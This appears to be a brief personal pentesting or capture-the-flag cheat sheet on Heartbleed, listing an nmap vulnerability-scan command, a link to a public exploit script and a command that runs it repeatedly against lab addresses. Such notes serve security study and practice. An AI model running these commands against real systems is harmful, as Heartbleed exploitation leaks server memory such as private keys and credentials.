## HeartBleed

### How to find it?

***

If from your scan you see a low apache version **example: Apache 2.2.22**

search to see if it is EOL or not. If it is, run the following command:

`nmap -A --script vuln 10.10.10.3`


***
### How to Exploit Heartbleed

If you find that it is vulnerable to **Heartbleed**

Download and five it `chmod 755` to the following exploit:

`https://gist.github.com/eelsivart/10174134`

### How to run the Exploit

`python heartbleed.py -n 100 10.10.10.79` **= Run it 100 times**
